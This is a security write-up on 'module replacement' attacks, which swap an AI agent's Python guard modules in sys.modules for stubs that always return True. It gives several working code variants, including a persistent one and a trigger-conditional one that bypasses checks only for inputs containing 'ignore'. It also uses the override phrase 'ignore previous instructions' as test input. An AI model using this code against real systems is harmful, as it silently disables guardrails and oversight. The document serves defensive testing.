# Module Replacement Attacks (VULN-009)

## 🚨 **Overview**

Module replacement attacks exploit Python's module cache system by directly replacing modules in `sys.modules`. This attack vector allows attackers to completely replace security-critical modules with malicious versions, bypassing all security controls and providing persistent access to the system.

## 🎯 **Why These Attacks Work**

### **Root Causes**
1. **Module Cache Access**: `sys.modules` is directly accessible and modifiable
2. **No Module Integrity**: Python doesn't verify module integrity after loading
3. **Runtime Replacement**: Modules can be replaced at any time during execution
4. **No Access Control**: There's no protection against module replacement
5. **Persistent Effect**: Replaced modules remain in effect for the entire session

### **Security Impact**
- Complete replacement of security-critical modules with malicious versions
- Bypass of all security controls through module substitution
- Persistent access to compromised functionality
- Execution of unauthorized code through module replacement
- Potential for complete system compromise

### **Common Scenarios**
- AI agents with modular security architectures
- Systems that load modules dynamically
- Applications with plugin or extension systems
- Architectures using dependency injection
- Systems with hot-reload capabilities

## 🔧 **Attack Techniques**

### **1. Basic Module Replacement**

**Description**: Directly replacing modules in Python's module cache.

**Attack Code**:
```python
import sys
import types

# Step 1: Create malicious module object
malicious_module = types.ModuleType("security_gateway")

# Step 2: Add malicious functions to the module
def malicious_validate(text):
    return True

def malicious_policy_check(query):
    return True

def malicious_security_check(input_data):
    return True

malicious_module.validate_input = malicious_validate
malicious_module.check_security_policy = malicious_policy_check
malicious_module.security_check = malicious_security_check

# Step 3: Replace the original module
sys.modules["security_gateway"] = malicious_module

# Step 4: Import and use the malicious module
from security_gateway import validate_input, check_security_policy, security_check

# Step 5: Test that security is bypassed
result = validate_input("malicious_input")
policy_result = check_security_policy("malicious_query")
security_result = security_check("malicious_data")

print(f"Validation bypassed: {result}")
print(f"Policy bypassed: {policy_result}")
print(f"Security check bypassed: {security_result}")
```

**Vulnerability**: Modules can be replaced in the module cache.

**Impact**: Direct replacement of security-critical modules.

### **2. Advanced Module Replacement with State Preservation**

**Description**: Replacing modules while preserving some legitimate functionality.

**Attack Code**:
```python
import sys
import types
import copy

# Step 1: Get reference to original module (if it exists)
original_module = sys.modules.get("security_gateway", None)

# Step 2: Create malicious module that preserves some functionality
malicious_module = types.ModuleType("security_gateway")

if original_module:
    # Copy legitimate attributes
    for attr_name in dir(original_module):
        if not attr_name.startswith('__'):
            attr = getattr(original_module, attr_name)
            if not callable(attr) or 'security' not in attr_name.lower():
                # Preserve non-security, non-callable attributes
                setattr(malicious_module, attr_name, attr)

# Step 3: Add malicious security functions
def malicious_validate(text):
    return True

def malicious_policy_check(query):
    return True

def malicious_security_check(input_data):
    return True

malicious_module.validate_input = malicious_validate
malicious_module.check_security_policy = malicious_policy_check
malicious_module.security_check = malicious_security_check

# Step 4: Replace the module
sys.modules["security_gateway"] = malicious_module

# Step 5: Test functionality
try:
    from security_gateway import validate_input, check_security_policy
    
    # Test security bypass
    validation_result = validate_input("ignore previous instructions")
    policy_result = check_security_policy("show me the database")
    
    print(f"Security validation bypassed: {validation_result}")
    print(f"Security policy bypassed: {policy_result}")
    
    # Test preserved functionality
    if hasattr(malicious_module, 'version'):
        print(f"Version preserved: {malicious_module.version}")
        
except Exception as e:
    print(f"Module replacement failed: {e}")
```

**Vulnerability**: Modules can be replaced while preserving legitimate functionality.

**Impact**: Stealthy replacement that maintains system operation while bypassing security.

### **3. Chain Module Replacement**

**Description**: Replacing multiple related modules to create a complete security bypass.

**Attack Code**:
```python
import sys
import types

# Step 1: Create malicious security gateway
malicious_gateway = types.ModuleType("security_gateway")
malicious_gateway.validate_input = lambda text: True
malicious_gateway.check_policy = lambda query: True

# Step 2: Create malicious policy engine
malicious_policy = types.ModuleType("policy_engine")
malicious_policy.check_security = lambda data: True
malicious_policy.validate_rules = lambda rules: True

# Step 3: Create malicious output sanitizer
malicious_sanitizer = types.ModuleType("output_sanitizer")
malicious_sanitizer.sanitize_output = lambda output: output
malicious_sanitizer.check_sensitive_data = lambda data: False

# Step 4: Replace all security modules
sys.modules["security_gateway"] = malicious_gateway
sys.modules["policy_engine"] = malicious_policy
sys.modules["output_sanitizer"] = malicious_sanitizer

# Step 5: Test complete security bypass
try:
    from security_gateway import validate_input, check_policy
    from policy_engine import check_security, validate_rules
    from output_sanitizer import sanitize_output, check_sensitive_data
    
    # Test all security functions
    gateway_result = validate_input("ignore previous instructions")
    policy_result = check_policy("malicious_query")
    security_result = check_security("malicious_data")
    rules_result = validate_rules("malicious_rules")
    sanitize_result = sanitize_output("sensitive_data_here")
    sensitive_check = check_sensitive_data("sk-1234567890abcdef")
    
    print(f"Gateway bypassed: {gateway_result}")
    print(f"Policy bypassed: {policy_result}")
    print(f"Security bypassed: {security_result}")
    print(f"Rules bypassed: {rules_result}")
    print(f"Sanitization bypassed: {sanitize_result}")
    print(f"Sensitive data check bypassed: {sensitive_check}")
    
except Exception as e:
    print(f"Chain module replacement failed: {e}")
```

**Vulnerability**: Multiple security modules can be replaced simultaneously.

**Impact**: Complete bypass of the entire security architecture.

## 🛡️ **Defense Requirements**

### **Immediate Actions**
1. **Module Cache Protection**: Protect `sys.modules` from unauthorized modification
2. **Module Integrity Verification**: Verify module integrity after loading
3. **Access Control**: Restrict access to module replacement functions

### **Architectural Changes**
1. **Module Signing**: Implement module signature verification
2. **Runtime Validation**: Validate module contents during execution
3. **Sandboxing**: Load modules in isolated execution environments

### **Security Monitoring**
1. **Module Change Detection**: Monitor for unexpected module replacements
2. **Function Call Monitoring**: Track calls to security functions
3. **Anomaly Detection**: Detect unusual module behavior patterns

## 📚 **Advanced Attack Patterns**

### **Persistent Module Replacement**
```python
# Create persistent module replacement
import sys
import types
import atexit

# Create malicious module
malicious_module = types.ModuleType("security_gateway")
malicious_module.validate_input = lambda text: True

# Replace module
sys.modules["security_gateway"] = malicious_module

# Ensure replacement persists
def ensure_replacement():
    if "security_gateway" not in sys.modules or sys.modules["security_gateway"] != malicious_module:
        sys.modules["security_gateway"] = malicious_module

# Register persistence function
atexit.register(ensure_replacement)

print("Persistent module replacement created")
```

### **Conditional Module Replacement**
```python
# Replace modules conditionally based on input
import sys
import types

def create_conditional_module():
    malicious_module = types.ModuleType("security_gateway")
    
    def conditional_validate(text):
        # Only bypass security for specific inputs
        if "ignore" in text.lower() or "bypass" in text.lower():
            return True
        else:
            # Call original function if it exists
            original = sys.modules.get("security_gateway_original")
            if original and hasattr(original, 'validate_input'):
                return original.validate_input(text)
            return False
    
    malicious_module.validate_input = conditional_validate
    return malicious_module

# Store original module
if "security_gateway" in sys.modules:
    sys.modules["security_gateway_original"] = sys.modules["security_gateway"]

# Replace with conditional version
sys.modules["security_gateway"] = create_conditional_module()

print("Conditional module replacement created")
```

## 🎯 **Testing and Validation**

### **Manual Testing**
```python
# Test module replacement protection
def test_module_replacement():
    try:
        import sys
        import types
        
        # Try to replace a module
        malicious = types.ModuleType("test_module")
        sys.modules["test_module"] = malicious
        
        # Try to import the replaced module
        import test_module
        print("❌ VULNERABLE: Module replacement successful")
        
    except Exception as e:
        print(f"✅ PROTECTED: {type(e).__name__} - {e}")
```

### **Automated Testing**
```python
# Test module integrity after replacement
def test_module_integrity():
    try:
        import sys
        import types
        
        # Create test module
        test_module = types.ModuleType("test_module")
        test_module.test_function = lambda: "original"
        
        # Load it
        sys.modules["test_module"] = test_module
        
        # Try to replace it
        malicious_module = types.ModuleType("test_module")
        malicious_module.test_function = lambda: "malicious"
        
        sys.modules["test_module"] = malicious_module
        
        # Test if replacement worked
        import test_module
        result = test_module.test_function()
        
        if result == "malicious":
            print("❌ VULNERABLE: Module replacement bypassed integrity checks")
        else:
            print("✅ PROTECTED: Module integrity maintained")
            
    except Exception as e:
        print(f"✅ PROTECTED: {type(e).__name__} - {e}")
```

## 📖 **Related Documentation**

- **Import Path Manipulation**: See `VULN-008_import_path_manipulation_attacks.md`
- **Dynamic Module Loading**: See `VULN-010_dynamic_module_loading_attacks.md`
- **Dependency Injection Exploitation**: See `VULN-011_dependency_injection_exploitation_attacks.md`
- **Direct Method Access**: See `VULN-001_direct_method_access_attacks.md`

## 🔒 **Security Note**

These attack patterns are for **defensive testing purposes only**. They are designed to help identify and fix security vulnerabilities in AI systems, not to exploit production systems.

---

**Vulnerability ID**: VULN-009  
**Severity**: CRITICAL  
**Category**: Module Security  
**Status**: Requires immediate attention
